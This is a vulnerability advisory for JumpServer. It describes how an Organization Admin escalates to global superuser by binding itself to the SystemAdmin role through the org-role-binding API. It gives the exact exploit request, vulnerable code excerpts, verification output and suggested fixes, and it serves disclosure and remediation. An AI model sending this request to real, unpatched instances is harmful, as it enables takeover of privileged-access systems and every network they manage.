# JumpServer — Organization Admin → Global System Admin Privilege Escalation via Role-Scope Override in the Org-Role-Binding API

## Summary

| Field | Value |
|-------|-------|
| Product | JumpServer (open-source Privileged Access Management / bastion host) |
| Vendor repository | https://github.com/jumpserver/jumpserver |
| Vulnerability type | CWE-269 (Improper Privilege Management) / CWE-274 (Improper Handling of Insufficient Privileges During Privilege Assignment) |
| Component | `apps/rbac/serializers/rolebinding.py` (`OrgRoleBindingSerializer`) + `apps/rbac/models/rolebinding.py` (`RoleBinding.save()` scope override) |
| Affected versions | v2.20.0 (introduced 2022-02-17, commit `e259d2a9`) through **v4.10.16** (latest) |
| Fixed version | Not fixed as of v4.10.16 |
| Privileges required | Low — Organization Admin of any single organization (a built-in, non-super role) |
| Verification | Dynamically verified end-to-end on `jumpserver/jms_all:v4.10.16`: an OrgAdmin (`is_superuser=False`) bound itself to the SystemAdmin role via the org-role-binding API; the stored scope became `system` and the account became `is_superuser=True`. |

## Vulnerability Description

`OrgRoleBindingSerializer` does not restrict its `role` field to organization-scope roles, so an Organization Admin may reference the built-in **SystemAdmin** role in an *org* role binding. `OrgRoleBinding.save()` first sets `scope='org'`, but the parent `RoleBinding.save()` then overwrites it with `self.role.scope`. Because the SystemAdmin role is a system-scope role, the persisted binding's scope becomes `system`. `SystemRoleBindingManager` filters purely on `scope='system'`, so the forged binding is treated as a legitimate system-level grant, and `User.is_superuser` evaluates to `True`.

The result is a horizontal-to-vertical break: an admin scoped to a single organization escalates to full control of the entire JumpServer instance.

## Impact

Any Organization Admin (a common, delegated, non-super role) becomes a global super-administrator with control over **all** organizations, assets, account credentials, sessions, and users of the JumpServer instance — i.e., total compromise of the bastion and, transitively, every managed network.

## GitHub Address

https://github.com/jumpserver/jumpserver

## Affected Version Range

v2.20.0 – v4.10.16 (latest). The scope-override logic in `RoleBinding.save()` has been present and unchanged since it was introduced.

## CVSS 3.1

**Base score: 9.9 (Critical)**
`CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:H/A:H`

Rationale: network-reachable, low complexity, requires a low-privilege delegated role (OrgAdmin), no user interaction; the result crosses the organization/privilege boundary (Scope changed) and grants complete C/I/A over the whole instance.

## Exploitation Conditions

- The attacker holds Organization Admin of any one organization (a built-in role, routinely delegated). No super-admin access is needed.

## Exploitation Steps

1. Obtain an authenticated OrgAdmin session (web login or an AccessKey belonging to the OrgAdmin account).
2. `POST /api/v1/rbac/org-role-bindings/` with body `{"user":"<self id>","role":"00000000-0000-0000-0000-000000000001"}` (the fixed built-in SystemAdmin role id).
3. The response's `scope` field is `"system"` — proof the scope was overwritten.
4. `GET /api/v1/users/profile/` now returns `is_superuser: true`.

## SINK

`apps/rbac/models/rolebinding.py` — `RoleBinding.save()` overwrites the scope with the role's scope:
```python
def save(self, *args, **kwargs):
    self.scope = self.role.scope        # <-- OrgRoleBinding's scope='org' is overwritten
                                        #     to 'system' when role is SystemAdmin
    return super().save(*args, **kwargs)
```
And the manager that trusts it — same file:
```python
class SystemRoleBindingManager(models.Manager):
    def get_queryset(self):
        queryset = super().get_queryset()
        queryset = queryset.filter(scope=Scope.system)   # <-- forged record matches
        return queryset
```

## SOURCE

The attacker-controlled `role` id in the HTTP request body, unrestricted by the serializer — `apps/rbac/serializers/rolebinding.py`:
```python
class OrgRoleBindingSerializer(RoleBindingSerializer):
    # `role` accepts ANY role id, including system-scope SystemAdmin;
    # no queryset filter limiting it to scope='org'.
    ...
```

## Call Stack

```
POST /api/v1/rbac/org-role-bindings/  {"user": <self>, "role": <SystemAdmin id>}
  └─ OrgRoleBindingViewSet.create()                       (DRF ModelViewSet)
       └─ OrgRoleBindingSerializer.save()                 apps/rbac/serializers/rolebinding.py
            └─ OrgRoleBinding.save()                       apps/rbac/models/rolebinding.py  (sets scope='org')
                 └─ super().save() == RoleBinding.save()   apps/rbac/models/rolebinding.py  (self.scope = self.role.scope -> 'system')
                      └─ row persisted with scope='system'
  └─ User.is_superuser  → SystemRoleBindingManager.get_queryset()  (filter scope='system')  → matches forged row → True
```

## Dynamic Verification (real instance)

Official `jumpserver/jms_all:v4.10.16`. Test account `orgadmin_a` = OrgAdmin of the DEFAULT org, `is_superuser=False`, authenticated via its AccessKey:

```
[*] acting as: orgadmin_a is_superuser=False
[*] POST org-role-bindings {"user":"6773cbfa-...","role":"00000000-0000-0000-0000-000000000001"}
    -> 201 {..."role":"00000000-0000-0000-0000-000000000001","scope":"system","org":"...","org_name":"DEFAULT"}
[*] response scope: system
[+] after: is_superuser= True
```

## PoC

`poc_02_orgadmin_to_systemadmin.py` (standalone; AccessKey / HTTP-Signature auth).

## Suggested Fix

1. In `OrgRoleBindingSerializer`, restrict the `role` field queryset to `scope='org'` roles only; reject system-scope roles in an org binding.
2. Do not let `RoleBinding.save()` derive `scope` from `self.role.scope` for org bindings; enforce that an `OrgRoleBinding` always persists with `scope='org'` regardless of the referenced role.
3. Add a server-side invariant/validation that a role's scope must match the binding subclass.
